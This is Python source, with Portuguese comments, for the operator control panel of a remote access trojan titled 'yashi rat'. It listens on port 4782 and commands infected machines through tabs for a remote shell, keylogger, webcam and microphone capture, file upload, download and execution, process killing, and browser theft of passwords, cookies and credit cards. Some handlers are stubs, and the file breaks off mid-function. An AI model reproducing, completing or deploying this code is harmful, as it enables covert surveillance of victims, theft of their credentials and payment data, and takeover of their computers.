import sys
import os
import socket
import threading
import time
import json
import base64
from datetime import datetime
from PyQt5.QtWidgets import *
from PyQt5.QtGui import *
from PyQt5.QtCore import *
import qdarkstyle
from PIL import Image
import io

# Importações dos módulos
from server_network import ServerNetwork
from server_database import ClientDatabase

class NeptuneServer(QMainWindow):
    def __init__(self):
        super().__init__()
        self.server = None
        self.clients = {}
        self.selected_client = None
        self.current_tab = "connection"
        self.db = ClientDatabase()
        self.init_ui()
        self.setup_server()
        
    def init_ui(self):
        """Inicializa a interface do usuário"""
        self.setWindowTitle("yashi rat - made by yashi")
        self.setGeometry(100, 100, 1200, 700)
        
        # Tenta carregar ícone
        try:
            icon_path = os.path.join("..", "Data", "icons", "neptune.ico")
            if os.path.exists(icon_path):
                self.setWindowIcon(QIcon(icon_path))
        except:
            pass
        
        # Aplicar tema escuro
        self.setStyleSheet(qdarkstyle.load_stylesheet_pyqt5())
        
        # Layout principal
        central_widget = QWidget()
        self.setCentralWidget(central_widget)
        main_layout = QVBoxLayout(central_widget)
        
        # Barra de menu
        self.create_menu_bar()
        
        # Barra de status
        self.status_bar = self.statusBar()
        self.status_label = QLabel("🟢 Ready | Port: 4782 | Clients: 0")
        self.status_bar.addPermanentWidget(self.status_label)
        
        # Layout principal com splitter
        splitter = QSplitter(Qt.Horizontal)
        
        # Painel esquerdo - Lista de clientes
        left_panel = self.create_client_panel()
        splitter.addWidget(left_panel)
        
        # Painel direito - Abas de funcionalidades
        right_panel = self.create_function_panel()
        splitter.addWidget(right_panel)
        
        splitter.setSizes([300, 900])
        main_layout.addWidget(splitter)
        
    def create_menu_bar(self):
        """Cria a barra de menu"""
        menubar = self.menuBar()
        
        # Menu File
        file_menu = menubar.addMenu('File')
        
        new_action = QAction('New Session', self)
        new_action.setShortcut('Ctrl+N')
        file_menu.addAction(new_action)
        
        save_action = QAction('Save Logs', self)
        save_action.setShortcut('Ctrl+S')
        file_menu.addAction(save_action)
        
        file_menu.addSeparator()
        
        exit_action = QAction('Exit', self)
        exit_action.setShortcut('Ctrl+Q')
        exit_action.triggered.connect(self.close)
        file_menu.addAction(exit_action)
        
        # Menu View
        view_menu = menubar.addMenu('View')
        
        refresh_action = QAction('Refresh', self)
        refresh_action.setShortcut('F5')
        view_menu.addAction(refresh_action)
        
        # Menu Tools
        tools_menu = menubar.addMenu('Tools')
        
        builder_action = QAction('Client Builder', self)
        builder_action.triggered.connect(self.open_builder)
        tools_menu.addAction(builder_action)
        
        # Menu Help
        help_menu = menubar.addMenu('Help')
        
        about_action = QAction('About yashi rat', self)
        about_action.triggered.connect(self.show_about)
        help_menu.addAction(about_action)
        
    def create_client_panel(self):
        """Cria o painel de lista de clientes"""
        panel = QWidget()
        layout = QVBoxLayout(panel)
        
        # Título
        title = QLabel("📡 Connected Clients")
        title.setStyleSheet("font-size: 14pt; font-weight: bold; padding: 10px;")
        layout.addWidget(title)
        
        # Barra de pesquisa
        search_layout = QHBoxLayout()
        self.search_input = QLineEdit()
        self.search_input.setPlaceholderText("Search clients...")
        self.search_input.textChanged.connect(self.filter_clients)
        search_layout.addWidget(self.search_input)
        
        clear_btn = QPushButton("Clear")
        clear_btn.clicked.connect(lambda: self.search_input.clear())
        search_layout.addWidget(clear_btn)
        layout.addLayout(search_layout)
        
        # Lista de clientes
        self.client_list = QListWidget()
        self.client_list.setStyleSheet("""
            QListWidget {
                border: 1px solid #555;
                border-radius: 5px;
                padding: 5px;
            }
            QListWidget::item {
                padding: 10px;
                border-bottom: 1px solid #333;
            }
            QListWidget::item:selected {
                background-color: #2a82da;
                color: white;
            }
        """)
        self.client_list.itemClicked.connect(self.select_client)
        layout.addWidget(self.client_list)
        
        # Estatísticas
        stats_widget = QWidget()
        stats_layout = QVBoxLayout(stats_widget)
        
        self.client_count = QLabel("Total Clients: 0")
        self.active_count = QLabel("Active: 0")
        self.idle_count = QLabel("Idle: 0")
        
        for label in [self.client_count, self.active_count, self.idle_count]:
            label.setStyleSheet("padding: 5px;")
            stats_layout.addWidget(label)
        
        layout.addWidget(stats_widget)
        
        return panel
    
    # ====== MÉTODO ADICIONADO PARA CORRIGIR O ERRO ======
    
    def filter_clients(self):
        """Filtra clientes na lista baseado na pesquisa"""
        search_text = self.search_input.text().lower()
        
        for i in range(self.client_list.count()):
            item = self.client_list.item(i)
            item_text = item.text().lower()
            
            # Mostra se o texto da pesquisa está no item ou se pesquisa está vazia
            if search_text in item_text or not search_text:
                item.setHidden(False)
            else:
                item.setHidden(True)
    
    # ====== FIM DO MÉTODO ADICIONADO ======
        
    def create_function_panel(self):
        """Cria o painel com abas de funcionalidades"""
        panel = QWidget()
        layout = QVBoxLayout(panel)
        
        # Abas
        self.tab_widget = QTabWidget()
        self.tab_widget.setTabPosition(QTabWidget.North)
        self.tab_widget.setStyleSheet("""
            QTabWidget::pane {
                border: 1px solid #555;
                border-radius: 5px;
            }
            QTabBar::tab {
                padding: 10px 20px;
                margin-right: 2px;
            }
            QTabBar::tab:selected {
                background-color: #2a82da;
                color: white;
            }
        """)
        
        # Aba: Connection
        self.connection_tab = self.create_connection_tab()
        self.tab_widget.addTab(self.connection_tab, "🔌 Connection")
        
        # Aba: Microphone
        self.microphone_tab = self.create_microphone_tab()
        self.tab_widget.addTab(self.microphone_tab, "🎤 Microphone")
        
        # Aba: File Manager
        self.file_tab = self.create_file_tab()
        self.tab_widget.addTab(self.file_tab, "📁 File Manager")
        
        # Aba: Process Manager
        self.process_tab = self.create_process_tab()
        self.tab_widget.addTab(self.process_tab, "⚙️ Process Manager")
        
        # Aba: Remote Shell
        self.shell_tab = self.create_shell_tab()
        self.tab_widget.addTab(self.shell_tab, "💻 Remote Shell")
        
        # Aba: Keylogger
        self.keylogger_tab = self.create_keylogger_tab()
        self.tab_widget.addTab(self.keylogger_tab, "⌨️ Keylogger")
        
        # Aba: Webcam
        self.webcam_tab = self.create_webcam_tab()
        self.tab_widget.addTab(self.webcam_tab, "📷 Webcam")
        
        # Aba: Browser
        self.browser_tab = self.create_browser_tab()
        self.tab_widget.addTab(self.browser_tab, "🌐 Browser")
        
        layout.addWidget(self.tab_widget)
        
        return panel
        
    def create_connection_tab(self):
        """Cria a aba de conexão"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Informações do cliente
        info_group = QGroupBox("Client Information")
        info_layout = QVBoxLayout(info_group)
        
        self.client_info = QTextEdit()
        self.client_info.setReadOnly(True)
        self.client_info.setMaximumHeight(150)
        info_layout.addWidget(self.client_info)
        
        layout.addWidget(info_group)
        
        # Controles
        controls_group = QGroupBox("Controls")
        controls_layout = QHBoxLayout(controls_group)
        
        self.ping_btn = QPushButton("Ping")
        self.ping_btn.clicked.connect(self.ping_client)
        
        self.disconnect_btn = QPushButton("Disconnect")
        self.disconnect_btn.clicked.connect(self.disconnect_client)
        
        self.uninstall_btn = QPushButton("Uninstall")
        self.uninstall_btn.clicked.connect(self.uninstall_client)
        
        for btn in [self.ping_btn, self.disconnect_btn, self.uninstall_btn]:
            btn.setEnabled(False)
            controls_layout.addWidget(btn)
        
        controls_layout.addStretch()
        layout.addWidget(controls_group)
        
        # Logs
        log_group = QGroupBox("Connection Logs")
        log_layout = QVBoxLayout(log_group)
        
        self.connection_log = QTextEdit()
        self.connection_log.setReadOnly(True)
        log_layout.addWidget(self.connection_log)
        
        layout.addWidget(log_group)
        
        return tab
        
    def create_microphone_tab(self):
        """Cria a aba do microfone"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Controles de gravação
        controls_group = QGroupBox("Recording Controls")
        controls_layout = QVBoxLayout(controls_group)
        
        # Duração
        duration_layout = QHBoxLayout()
        duration_layout.addWidget(QLabel("Duration (seconds):"))
        
        self.record_duration = QSpinBox()
        self.record_duration.setRange(5, 300)
        self.record_duration.setValue(30)
        duration_layout.addWidget(self.record_duration)
        
        controls_layout.addLayout(duration_layout)
        
        # Botões
        button_layout = QHBoxLayout()
        
        self.record_start_btn = QPushButton("🎙️ Start Recording")
        self.record_start_btn.clicked.connect(self.start_recording)
        
        self.record_stop_btn = QPushButton("⏹️ Stop Recording")
        self.record_stop_btn.clicked.connect(self.stop_recording)
        self.record_stop_btn.setEnabled(False)
        
        button_layout.addWidget(self.record_start_btn)
        button_layout.addWidget(self.record_stop_btn)
        
        controls_layout.addLayout(button_layout)
        layout.addWidget(controls_group)
        
        # Progresso
        self.record_progress = QProgressBar()
        self.record_progress.setVisible(False)
        layout.addWidget(self.record_progress)
        
        # Status
        self.record_status = QLabel("Ready to record")
        self.record_status.setAlignment(Qt.AlignCenter)
        layout.addWidget(self.record_status)
        
        # Lista de gravações
        recordings_group = QGroupBox("Recordings")
        recordings_layout = QVBoxLayout(recordings_group)
        
        self.recordings_list = QListWidget()
        self.recordings_list.itemDoubleClicked.connect(self.play_recording)
        recordings_layout.addWidget(self.recordings_list)
        
        # Botões de gravação
        record_btns = QHBoxLayout()
        play_btn = QPushButton("Play")
        play_btn.clicked.connect(lambda: self.play_recording(self.recordings_list.currentItem()))
        delete_btn = QPushButton("Delete")
        delete_btn.clicked.connect(self.delete_recording)
        save_btn = QPushButton("Save As...")
        save_btn.clicked.connect(self.save_recording)
        
        for btn in [play_btn, delete_btn, save_btn]:
            record_btns.addWidget(btn)
        
        recordings_layout.addLayout(record_btns)
        layout.addWidget(recordings_group)
        
        return tab
        
    def create_file_tab(self):
        """Cria a aba do gerenciador de arquivos"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Barra de navegação
        nav_layout = QHBoxLayout()
        
        self.file_path = QLineEdit()
        self.file_path.setText("C:\\")
        self.file_path.returnPressed.connect(self.browse_files)
        
        browse_btn = QPushButton("Browse")
        browse_btn.clicked.connect(self.browse_files)
        
        nav_layout.addWidget(QLabel("Path:"))
        nav_layout.addWidget(self.file_path)
        nav_layout.addWidget(browse_btn)
        
        layout.addLayout(nav_layout)
        
        # Lista de arquivos
        self.file_list = QTableWidget()
        self.file_list.setColumnCount(4)
        self.file_list.setHorizontalHeaderLabels(["Name", "Size", "Type", "Modified"])
        self.file_list.horizontalHeader().setStretchLastSection(True)
        self.file_list.setSelectionBehavior(QTableWidget.SelectRows)
        self.file_list.doubleClicked.connect(self.on_file_double_click)
        
        layout.addWidget(self.file_list)
        
        # Controles de arquivo
        file_controls = QHBoxLayout()
        
        upload_btn = QPushButton("📤 Upload")
        upload_btn.clicked.connect(self.upload_file)
        
        download_btn = QPushButton("📥 Download")
        download_btn.clicked.connect(self.download_file)
        
        delete_btn = QPushButton("🗑️ Delete")
        delete_btn.clicked.connect(self.delete_file)
        
        execute_btn = QPushButton("⚡ Execute")
        execute_btn.clicked.connect(self.execute_file)
        
        for btn in [upload_btn, download_btn, delete_btn, execute_btn]:
            file_controls.addWidget(btn)
        
        layout.addLayout(file_controls)
        
        return tab
        
    def create_process_tab(self):
        """Cria a aba do gerenciador de processos"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Barra de ferramentas
        toolbar = QHBoxLayout()
        
        refresh_btn = QPushButton("🔄 Refresh")
        refresh_btn.clicked.connect(self.refresh_processes)
        
        kill_btn = QPushButton("🔴 Kill Process")
        kill_btn.clicked.connect(self.kill_process)
        
        self.process_filter = QLineEdit()
        self.process_filter.setPlaceholderText("Filter processes...")
        self.process_filter.textChanged.connect(self.filter_processes)
        
        toolbar.addWidget(refresh_btn)
        toolbar.addWidget(kill_btn)
        toolbar.addStretch()
        toolbar.addWidget(QLabel("Filter:"))
        toolbar.addWidget(self.process_filter)
        
        layout.addLayout(toolbar)
        
        # Lista de processos
        self.process_table = QTableWidget()
        self.process_table.setColumnCount(6)
        self.process_table.setHorizontalHeaderLabels(["PID", "Name", "CPU %", "Memory", "User", "Status"])
        self.process_table.horizontalHeader().setStretchLastSection(True)
        self.process_table.setSelectionBehavior(QTableWidget.SelectRows)
        
        layout.addWidget(self.process_table)
        
        return tab
        
    def create_shell_tab(self):
        """Cria a aba do terminal remoto"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Terminal
        self.shell_output = QTextEdit()
        self.shell_output.setReadOnly(True)
        self.shell_output.setFont(QFont("Courier New", 10))
        
        layout.addWidget(self.shell_output)
        
        # Entrada de comando
        command_layout = QHBoxLayout()
        
        self.shell_input = QLineEdit()
        self.shell_input.setPlaceholderText("Enter command...")
        self.shell_input.returnPressed.connect(self.execute_shell_command)
        
        send_btn = QPushButton("Send")
        send_btn.clicked.connect(self.execute_shell_command)
        
        clear_btn = QPushButton("Clear")
        clear_btn.clicked.connect(lambda: self.shell_output.clear())
        
        command_layout.addWidget(self.shell_input)
        command_layout.addWidget(send_btn)
        command_layout.addWidget(clear_btn)
        
        layout.addLayout(command_layout)
        
        return tab
        
    def create_keylogger_tab(self):
        """Cria a aba do keylogger"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Controles
        controls_group = QGroupBox("Keylogger Controls")
        controls_layout = QHBoxLayout(controls_group)
        
        self.keylogger_start_btn = QPushButton("▶️ Start")
        self.keylogger_start_btn.clicked.connect(self.start_keylogger)
        
        self.keylogger_stop_btn = QPushButton("⏹️ Stop")
        self.keylogger_stop_btn.clicked.connect(self.stop_keylogger)
        self.keylogger_stop_btn.setEnabled(False)
        
        self.keylogger_get_btn = QPushButton("📄 Get Logs")
        self.keylogger_get_btn.clicked.connect(self.get_keylogger_logs)
        
        self.keylogger_clear_btn = QPushButton("🗑️ Clear")
        self.keylogger_clear_btn.clicked.connect(self.clear_keylogger_logs)
        
        for btn in [self.keylogger_start_btn, self.keylogger_stop_btn, 
                   self.keylogger_get_btn, self.keylogger_clear_btn]:
            controls_layout.addWidget(btn)
        
        controls_layout.addStretch()
        layout.addWidget(controls_group)
        
        # Logs do keylogger
        self.keylogger_output = QTextEdit()
        self.keylogger_output.setReadOnly(True)
        self.keylogger_output.setFont(QFont("Courier New", 10))
        
        layout.addWidget(self.keylogger_output)
        
        # Estatísticas
        stats_layout = QHBoxLayout()
        
        self.keystroke_count = QLabel("Keystrokes: 0")
        self.window_title = QLabel("Window: Unknown")
        self.last_key = QLabel("Last Key: None")
        
        for label in [self.keystroke_count, self.window_title, self.last_key]:
            stats_layout.addWidget(label)
        
        stats_layout.addStretch()
        layout.addLayout(stats_layout)
        
        return tab
        
    def create_webcam_tab(self):
        """Cria a aba da webcam"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Visualização
        self.webcam_display = QLabel()
        self.webcam_display.setAlignment(Qt.AlignCenter)
        self.webcam_display.setStyleSheet("""
            QLabel {
                border: 2px solid #555;
                border-radius: 5px;
                background-color: #1a1a1a;
            }
        """)
        self.webcam_display.setText("Webcam feed will appear here")
        layout.addWidget(self.webcam_display)
        
        # Controles
        controls_layout = QHBoxLayout()
        
        self.webcam_start_btn = QPushButton("▶️ Start Stream")
        self.webcam_start_btn.clicked.connect(self.start_webcam)
        
        self.webcam_stop_btn = QPushButton("⏹️ Stop Stream")
        self.webcam_stop_btn.clicked.connect(self.stop_webcam)
        self.webcam_stop_btn.setEnabled(False)
        
        self.webcam_snap_btn = QPushButton("📸 Take Snapshot")
        self.webcam_snap_btn.clicked.connect(self.take_snapshot)
        
        self.webcam_record_btn = QPushButton("🎥 Record Video")
        self.webcam_record_btn.clicked.connect(self.record_video)
        
        for btn in [self.webcam_start_btn, self.webcam_stop_btn, 
                   self.webcam_snap_btn, self.webcam_record_btn]:
            controls_layout.addWidget(btn)
        
        controls_layout.addStretch()
        layout.addLayout(controls_layout)
        
        # Lista de snapshots
        snapshots_group = QGroupBox("Snapshots")
        snapshots_layout = QVBoxLayout(snapshots_group)
        
        self.snapshots_list = QListWidget()
        self.snapshots_list.itemDoubleClicked.connect(self.view_snapshot)
        snapshots_layout.addWidget(self.snapshots_list)
        
        # Botões de snapshot
        snapshot_btns = QHBoxLayout()
        view_btn = QPushButton("View")
        view_btn.clicked.connect(lambda: self.view_snapshot(self.snapshots_list.currentItem()))
        delete_snap_btn = QPushButton("Delete")
        delete_snap_btn.clicked.connect(self.delete_snapshot)
        save_snap_btn = QPushButton("Save")
        save_snap_btn.clicked.connect(self.save_snapshot)
        
        for btn in [view_btn, delete_snap_btn, save_snap_btn]:
            snapshot_btns.addWidget(btn)
        
        snapshots_layout.addLayout(snapshot_btns)
        layout.addWidget(snapshots_group)
        
        return tab
        
    def create_browser_tab(self):
        """Cria a aba do navegador"""
        tab = QWidget()
        layout = QVBoxLayout(tab)
        
        # Seleção do navegador
        browser_layout = QHBoxLayout()
        browser_layout.addWidget(QLabel("Browser:"))
        
        self.browser_combo = QComboBox()
        self.browser_combo.addItems(["All", "Chrome", "Firefox", "Edge", "Opera", "Brave"])
        
        self.data_type_combo = QComboBox()
        self.data_type_combo.addItems(["Passwords", "History", "Cookies", "Credit Cards", "All Data"])
        
        get_data_btn = QPushButton("🚀 Get Data")
        get_data_btn.clicked.connect(self.get_browser_data)
        
        browser_layout.addWidget(self.browser_combo)
        browser_layout.addWidget(self.data_type_combo)
        browser_layout.addWidget(get_data_btn)
        browser_layout.addStretch()
        
        layout.addLayout(browser_layout)
        
        # Resultados
        self.browser_output = QTextEdit()
        self.browser_output.setReadOnly(True)
        self.browser_output.setFont(QFont("Courier New", 9))
        
        layout.addWidget(self.browser_output)
        
        # Botões de exportação
        export_layout = QHBoxLayout()
        
        save_json_btn = QPushButton("💾 Save as JSON")
        save_json_btn.clicked.connect(self.save_browser_json)
        
        save_csv_btn = QPushButton("📊 Save as CSV")
        save_csv_btn.clicked.connect(self.save_browser_csv)
        
        clear_btn = QPushButton("🗑️ Clear")
        clear_btn.clicked.connect(lambda: self.browser_output.clear())
        
        for btn in [save_json_btn, save_csv_btn, clear_btn]:
            export_layout.addWidget(btn)
        
        export_layout.addStretch()
        layout.addLayout(export_layout)
        
        return tab
        
    def setup_server(self):
        """Configura o servidor"""
        self.server = ServerNetwork(port=4782)
        self.server.client_connected.connect(self.add_client)
        self.server.client_disconnected.connect(self.remove_client)
        self.server.message_received.connect(self.handle_message)
        self.server.start()
        
        self.status_label.setText(f"🟢 Server running on port 4782 | Clients: 0")
        
    def add_client(self, client_id, client_info):
        """Adiciona um cliente à lista"""
        self.clients[client_id] = client_info
        
        # Adiciona à lista
        item = QListWidgetItem()
        item.setText(f"{client_info.get('hostname', 'Unknown')} ({client_info.get('ip', 'Unknown')})")
        item.setData(Qt.UserRole, client_id)
        
        # Ícone baseado no sistema operacional
        os_name = client_info.get('os', '').lower()
        if 'windows' in os_name:
            # Tenta carregar ícone
            try:
                icon_path = os.path.join("..", "Data", "icons", "windows.png")
                if os.path.exists(icon_path):
                    item.setIcon(QIcon(icon_path))
            except:
                pass
        elif 'linux' in os_name:
            try:
                icon_path = os.path.join("..", "Data", "icons", "linux.png")
                if os.path.exists(icon_path):
                    item.setIcon(QIcon(icon_path))
            except:
                pass
        elif 'mac' in os_name:
            try:
                icon_path = os.path.join("..", "Data", "icons", "mac.png")
                if os.path.exists(icon_path):
                    item.setIcon(QIcon(icon_path))
            except:
                pass
        else:
            try:
                icon_path = os.path.join("..", "Data", "icons", "computer.png")
                if os.path.exists(icon_path):
                    item.setIcon(QIcon(icon_path))
            except:
                pass
        
        self.client_list.addItem(item)
        
        # Atualiza estatísticas
        self.update_stats()
        
        # Adiciona ao banco de dados
        self.db.add_client(client_id, client_info)
        
        self.log_message(f"Client connected: {client_info.get('hostname')} ({client_info.get('ip')})")
        
    def remove_client(self, client_id):
        """Remove um cliente da lista"""
        if client_id in self.clients:
            del self.clients[client_id]
            
            # Remove da lista
            for i in range(self.client_list.count()):
                item = self.client_list.item(i)
                if item.data(Qt.UserRole) == client_id:
                    self.client_list.takeItem(i)
                    break
            
            # Atualiza estatísticas
            self.update_stats()
            
            # Remove do banco de dados
            self.db.remove_client(client_id)
            
            self.log_message(f"Client disconnected: {client_id}")
            
    def select_client(self, item):
        """Seleciona um cliente"""
        client_id = item.data(Qt.UserRole)
        if client_id in self.clients:
            self.selected_client = client_id
            client_info = self.clients[client_id]
            
            # Atualiza informações do cliente
            info_text = f"""Hostname: {client_info.get('hostname', 'Unknown')}
IP Address: {client_info.get('ip', 'Unknown')}
Operating System: {client_info.get('os', 'Unknown')}
Username: {client_info.get('username', 'Unknown')}
Privileges: {client_info.get('privileges', 'Unknown')}
CPU: {client_info.get('cpu', 'Unknown')}
RAM: {client_info.get('ram', 'Unknown')}
Antivirus: {client_info.get('antivirus', 'Unknown')}
Country: {client_info.get('country', 'Unknown')}
"""
            self.client_info.setText(info_text)
            
            # Habilita botões
            for btn in [self.ping_btn, self.disconnect_btn, self.uninstall_btn]:
                btn.setEnabled(True)
                
            self.log_message(f"Selected client: {client_info.get('hostname')}")
            
    def update_stats(self):
        """Atualiza estatísticas"""
        total = len(self.clients)
        active = sum(1 for c in self.clients.values() if c.get('status') == 'active')
        idle = total - active
        
        self.client_count.setText(f"Total Clients: {total}")
        self.active_count.setText(f"Active: {active}")
        self.idle_count.setText(f"Idle: {idle}")
        
        self.status_label.setText(f"🟢 Server running on port 4782 | Clients: {total}")
        
    def log_message(self, message):
        """Adiciona mensagem ao log"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.connection_log.append(f"[{timestamp}] {message}")
        
    def ping_client(self):
        """Envia ping para o cliente"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "ping")
            
    def disconnect_client(self):
        """Desconecta o cliente"""
        if self.selected_client:
            reply = QMessageBox.question(self, "Disconnect", 
                                       "Are you sure you want to disconnect this client?",
                                       QMessageBox.Yes | QMessageBox.No)
            
            if reply == QMessageBox.Yes:
                self.server.send_command(self.selected_client, "disconnect")
                
    def uninstall_client(self):
        """Desinstala o cliente remoto"""
        if self.selected_client:
            reply = QMessageBox.question(self, "Uninstall", 
                                       "Are you sure you want to uninstall the client?\nThis will remove all traces from the remote system.",
                                       QMessageBox.Yes | QMessageBox.No)
            
            if reply == QMessageBox.Yes:
                self.server.send_command(self.selected_client, "uninstall")
                
    def start_recording(self):
        """Inicia gravação de áudio"""
        if self.selected_client:
            duration = self.record_duration.value()
            self.server.send_command(self.selected_client, f"record_audio {duration}")
            
            self.record_start_btn.setEnabled(False)
            self.record_stop_btn.setEnabled(True)
            self.record_progress.setVisible(True)
            self.record_status.setText(f"Recording... ({duration}s)")
            
            # Inicia timer de progresso
            self.record_timer = QTimer()
            self.record_timer.timeout.connect(self.update_record_progress)
            self.record_timer.start(1000)
            
            self.record_progress.setMaximum(duration)
            self.record_progress.setValue(0)
            
    def stop_recording(self):
        """Para gravação de áudio"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "stop_record")
            
            self.record_start_btn.setEnabled(True)
            self.record_stop_btn.setEnabled(False)
            self.record_progress.setVisible(False)
            self.record_status.setText("Recording stopped")
            
            if hasattr(self, 'record_timer'):
                self.record_timer.stop()
                
    def update_record_progress(self):
        """Atualiza barra de progresso da gravação"""
        current = self.record_progress.value() + 1
        self.record_progress.setValue(current)
        
        if current >= self.record_progress.maximum():
            self.stop_recording()

                # ====== ADICIONA ESTES MÉTODOS ======
    
    def play_recording(self, item):
        """Reproduz uma gravação"""
        if item:
            filename = item.text()
            QMessageBox.information(self, "Play Recording", 
                                  f"Would play: {filename}\n(Feature not implemented)")
    
    def delete_recording(self):
        """Apaga uma gravação"""
        item = self.recordings_list.currentItem()
        if item:
            reply = QMessageBox.question(self, "Delete Recording",
                                       f"Delete {item.text()}?",
                                       QMessageBox.Yes | QMessageBox.No)
            if reply == QMessageBox.Yes:
                self.recordings_list.takeItem(self.recordings_list.row(item))
    
    def save_recording(self):
        """Salva uma gravação"""
        item = self.recordings_list.currentItem()
        if item:
            filename = item.text()
            QMessageBox.information(self, "Save Recording", 
                                  f"Would save: {filename}\n(Feature not implemented)")
    
    def on_file_double_click(self, index):
        """Lida com duplo clique em arquivo"""
        QMessageBox.information(self, "File", "Double-click on file")
    
    def refresh_processes(self):
        """Atualiza lista de processos"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "list_processes")
    
    def kill_process(self):
        """Mata um processo"""
        if self.selected_client:
            QMessageBox.information(self, "Kill Process", "Would kill process")
    
    def filter_processes(self):
        """Filtra processos"""
        QMessageBox.information(self, "Filter", "Would filter processes")
    
    def delete_file(self):
        """Apaga um arquivo"""
        if self.selected_client:
            QMessageBox.information(self, "Delete File", "Would delete file")
    
    def execute_file(self):
        """Executa um arquivo"""
        if self.selected_client:
            QMessageBox.information(self, "Execute File", "Would execute file")
    
    def clear_keylogger_logs(self):
        """Limpa logs do keylogger"""
        self.keylogger_output.clear()
    
    def take_snapshot(self):
        """Tira snapshot da webcam"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "take_snapshot")
    
    def record_video(self):
        """Grava vídeo da webcam"""
        if self.selected_client:
            QMessageBox.information(self, "Record Video", "Would record video")
    
    def view_snapshot(self, item):
        """Visualiza um snapshot"""
        if item:
            QMessageBox.information(self, "View Snapshot", f"View: {item.text()}")
    
    def delete_snapshot(self):
        """Apaga um snapshot"""
        item = self.snapshots_list.currentItem()
        if item:
            self.snapshots_list.takeItem(self.snapshots_list.row(item))
    
    def save_snapshot(self):
        """Salva um snapshot"""
        item = self.snapshots_list.currentItem()
        if item:
            QMessageBox.information(self, "Save Snapshot", f"Save: {item.text()}")
    
    def save_browser_json(self):
        """Salva dados do navegador como JSON"""
        data = self.browser_output.toPlainText()
        if data:
            QMessageBox.information(self, "Save JSON", "Would save as JSON")
    
    def save_browser_csv(self):
        """Salva dados do navegador como CSV"""
        data = self.browser_output.toPlainText()
        if data:
            QMessageBox.information(self, "Save CSV", "Would save as CSV")
    
    def save_logs(self):
        """Salva logs"""
        logs = self.connection_log.toPlainText()
        if logs:
            QMessageBox.information(self, "Save Logs", "Would save logs")
    
    def refresh_clients(self):
        """Atualiza lista de clientes"""
        QMessageBox.information(self, "Refresh", "Refreshing clients...")
    
    # ====== FIM DOS MÉTODOS ADICIONADOS ======
            
    def browse_files(self):
        """Navega pelos arquivos remotos"""
        if self.selected_client:
            path = self.file_path.text()
            self.server.send_command(self.selected_client, f"list_files {path}")
            
    def upload_file(self):
        """Faz upload de arquivo para o cliente"""
        if not self.selected_client:
            return
            
        file_path, _ = QFileDialog.getOpenFileName(self, "Select file to upload")
        if file_path:
            # Envia comando para upload
            remote_path = self.file_path.text()
            if not remote_path.endswith('\\'):
                remote_path += '\\'
                
            self.server.send_command(self.selected_client, f"upload {file_path} {remote_path}")
            
    def download_file(self):
        """Faz download de arquivo do cliente"""
        if not self.selected_client:
            return
            
        selected = self.file_list.selectedItems()
        if selected:
            file_name = selected[0].text()
            remote_path = self.file_path.text() + file_name
            
            save_path, _ = QFileDialog.getSaveFileName(self, "Save file as", file_name)
            if save_path:
                self.server.send_command(self.selected_client, f"download {remote_path} {save_path}")
                
    def execute_shell_command(self):
        """Executa comando no shell remoto"""
        if self.selected_client:
            command = self.shell_input.text()
            if command:
                self.shell_output.append(f"> {command}")
                self.server.send_command(self.selected_client, f"shell {command}")
                self.shell_input.clear()
                
    def start_keylogger(self):
        """Inicia o keylogger"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "start_keylogger")
            self.keylogger_start_btn.setEnabled(False)
            self.keylogger_stop_btn.setEnabled(True)
            
    def stop_keylogger(self):
        """Para o keylogger"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "stop_keylogger")
            self.keylogger_start_btn.setEnabled(True)
            self.keylogger_stop_btn.setEnabled(False)
            
    def get_keylogger_logs(self):
        """Obtém logs do keylogger"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "get_keylogger_logs")
            
    def start_webcam(self):
        """Inicia streaming da webcam"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "start_webcam")
            self.webcam_start_btn.setEnabled(False)
            self.webcam_stop_btn.setEnabled(True)
            
    def stop_webcam(self):
        """Para streaming da webcam"""
        if self.selected_client:
            self.server.send_command(self.selected_client, "stop_webcam")
            self.webcam_start_btn.setEnabled(True)
            self.webcam_stop_btn.setEnabled(False)
            
    def get_browser_data(self):
        """Obtém dados do navegador"""
        if self.selected_client:
            browser = self.browser_combo.currentText()
            data_type = self.data_type_combo.currentText()
            self.server.send_command(self.selected_client, f"get_browser_data {browser} {data_type}")
            
    def handle_message(self, client_id, message_type, data):
        """Processa mensagens recebidas dos clientes"""
        if message_type == "client_info":
            # Atualiza informações do cliente
            if client_id in self.clients:
                self.clients[client_id].update(data)
                
        elif message_type == "file_list":
            # Atualiza lista de arquivos
            self.update_file_list(data)
            
        elif message_type == "shell_output":
            # Exibe saída do shell
            self.shell_output.append(data)
            
        elif message_type == "keylogger_logs":
            # Exibe logs do keylogger
            self.keylogger_output.setText(data)
            
        elif message_type == "webcam_frame":
            # Exibe frame da webcam
            self.display_webcam_frame(data)
            
        elif message_type == "browser_data":
            # Exibe dados do navegador
            self.browser_output.setText(data)
            
        elif message_type == "audio_data":
            # Salva dados de áudio
            self.save_audio_data(data)
            
    def update_file_list(self, files):
        """Atualiza lista de arquivos"""
        self.file_list.setRowCount(0)
        
        for file_info in files:
            row = self.file_list.rowCount()
            self.file_list.insertRow(row)
            
            self.file_list.setItem(row, 0, QTableWidgetItem(file_info['name']))
            self.file_list.setItem(row, 1, QTableWidgetItem(file_info['size']))
            self.file_list.setItem(row, 2, QTableWidgetItem(file_info['type']))
            self.file_list.setItem(row, 3, QTableWidgetItem(file_info['modified']))
            
    def display_webcam_frame(self, image_data):
        """Exibe frame da webcam"""
        try:
            # Decodifica imagem
            image = Image.open(io.BytesIO(image_data))
            
            # Converte para QPixmap
            data = image.tobytes("raw", "RGB")
            qimage = QImage(data, image.width, image.height, QImage.Format_RGB888)
            pixmap = QPixmap.fromImage(qimage)
            
            # Redimensiona se necessário
            if pixmap.width() > self.webcam_display.width():
